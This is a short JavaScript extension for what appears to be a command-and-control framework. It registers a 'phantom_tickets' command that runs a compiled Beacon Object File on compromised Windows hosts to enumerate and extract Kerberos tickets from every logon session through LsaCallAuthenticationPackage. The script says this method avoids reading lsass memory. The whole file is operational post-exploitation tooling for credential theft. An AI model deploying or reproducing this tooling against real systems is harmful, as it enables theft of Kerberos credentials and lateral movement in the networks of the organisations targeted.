var __loadErr = "";
var cmd_phantom, phantom_group;

try {
    cmd_phantom = ax.create_command(
        "phantom_tickets",
        "Enumerate and extract Kerberos tickets via LsaCallAuthenticationPackage (no lsass memory access)",
        "phantom_tickets --all"
    );
    cmd_phantom.addArgBool("--list", "List only, do not retrieve kirbi bytes");
    cmd_phantom.addArgBool("--all",  "Walk every logon session (requires SeTcbPrivilege / SYSTEM)");

    cmd_phantom.setPreHook(function (id, cmdline, parsed_json) {
        let listOnly = parsed_json["--list"] ? 1 : 0;
        let wantAll  = parsed_json["--all"]  ? 1 : 0;
        let bof_params = ax.bof_pack("int,int", [listOnly, wantAll]);
        let bof_path   = ax.script_dir() + "_bin/phantom_tickets." + ax.arch(id) + ".o";
        ax.execute_alias(id, cmdline,
            'execute bof "' + bof_path + '" ' + bof_params,
            "BOF implementation: LsaPhantom tickets");
    });

    phantom_group = ax.create_commands_group("lsaphantom", [cmd_phantom]);
    ax.register_commands_group(phantom_group, ["beacon"], ["windows"], []);
} catch (e) {
    __loadErr = "LOAD ERROR: " + String(e) + " @line " + (e.lineNumber || "?");
}

var metadata = {
    name: "LsaPhantom-BOF",
    description: __loadErr || "LSASS-less Kerberos ticket extraction via documented LSA RPC."
};
